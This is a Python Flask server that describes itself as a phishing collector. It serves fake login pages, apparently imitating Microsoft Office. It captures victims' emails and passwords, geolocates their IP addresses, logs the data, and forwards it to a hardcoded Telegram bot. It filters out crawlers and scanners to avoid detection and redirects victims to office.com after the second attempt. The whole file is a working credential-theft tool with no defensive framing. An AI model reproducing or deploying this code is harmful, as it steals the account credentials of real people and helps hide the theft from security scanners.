"""Simple phishing collector - captures email + password only."""
import json, os, re, threading
from datetime import datetime
import requests
from flask import Flask, request, jsonify, send_from_directory

app = Flask(__name__, static_folder="templates")

TELEGRAM_BOT_TOKEN = "9166633757:AAHy-pDQ9XIg5uCt5nvnjhrCBazt6BMspCc"
TELEGRAM_CHAT_ID = "9214244443"
LOG_FILE = "captured.log"

# --- Bot/Junk Filter ---
BLOCKED_EMAILS = {"test@test.com", "admin@admin.com", "example@example.com", "noreply@noreply.com"}
BLOCKED_DOMAINS = {"test.com", "example.com", "mailinator.com", "tempmail.com", "guerrillamail.com", "yopmail.com"}
BLOCKED_PASSWORDS = {"123456", "password", "qwerty", "111111", "test", "asdf", "abc123"}
BOT_USER_AGENTS = ["bot", "crawl", "spider", "scanner", "curl", "wget", "python-requests", "headless", "lighthouse"]

def is_bot(email, password, user_agent):
    # Block known fake emails
    if email.lower() in BLOCKED_EMAILS:
        return True
    # Block disposable email domains
    domain = email.split("@")[-1].lower() if "@" in email else ""
    if domain in BLOCKED_DOMAINS:
        return True
    # Block empty or invalid emails
    if not email or "@" not in email or "." not in email.split("@")[-1]:
        return True
    # Block obviously fake passwords
    if password.lower() in BLOCKED_PASSWORDS:
        return True
    # Block bot user agents
    ua = (user_agent or "").lower()
    for pattern in BOT_USER_AGENTS:
        if pattern in ua:
            return True
    # Block emails that are too short or look like random strings
    local_part = email.split("@")[0] if "@" in email else ""
    if len(local_part) < 3:
        return True
    # Block repeated characters (aaaaa@...)
    if len(set(local_part)) <= 2:
        return True
    return False

def send_telegram(text):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "HTML"}
    def _post():
        try:
            requests.post(url, data=payload, timeout=10)
        except Exception as e:
            print(f"[!] Telegram failed: {e}")
    threading.Thread(target=_post, daemon=True).start()

def geolocate_ip(ip):
    if ip in ("127.0.0.1", "::1"): return "Localhost"
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}?fields=city,country,isp", timeout=5)
        d = r.json()
        return f"{d.get('city','?')}, {d.get('country','?')} ({d.get('isp','?')})"
    except:
        return "Unknown"

@app.route("/")
def bridge():
    return send_from_directory("templates", "bridge.html")

@app.route("/login")
def login_page():
    return send_from_directory("templates", "index.html")

@app.route("/collect", methods=["POST"])
def collect():
    email = request.form.get("email", "")
    password = request.form.get("password", "")
    attempt = request.form.get("attempt", "?")
    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr).split(",")[0].strip()
    user_agent = request.headers.get("User-Agent", "")

    # Skip bots/junk — still log them but don't notify
    if is_bot(email, password, user_agent):
        entry = {"email": email, "password": password, "attempt": attempt, "ip": client_ip, "time": datetime.utcnow().isoformat(), "bot": True}
        with open(LOG_FILE, "a") as f:
            f.write(json.dumps(entry) + "\n")
        return jsonify({"status": "ok"})

    location = geolocate_ip(client_ip)
    timestamp = datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

    entry = {"email": email, "password": password, "attempt": attempt, "ip": client_ip, "location": location, "time": timestamp}
    with open(LOG_FILE, "a") as f:
        f.write(json.dumps(entry) + "\n")

    send_telegram(
        f"🔑 CREDENTIALS CAPTURED\n"
        f"{'─' * 30}\n"
        f" Email: <code>{email}</code>\n"
        f" Password: <code>{password}</code>\n"
        f" Attempt: {attempt}\n"
        f"{'─' * 30}\n"
        f" IP: {client_ip}\n"
        f" Location: {location}\n"
        f" Time: {timestamp}"
    )

    if int(attempt) >= 2:
        return jsonify({"status": "ok", "redirect": "https://www.office.com"})

    return jsonify({"status": "ok"})

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)
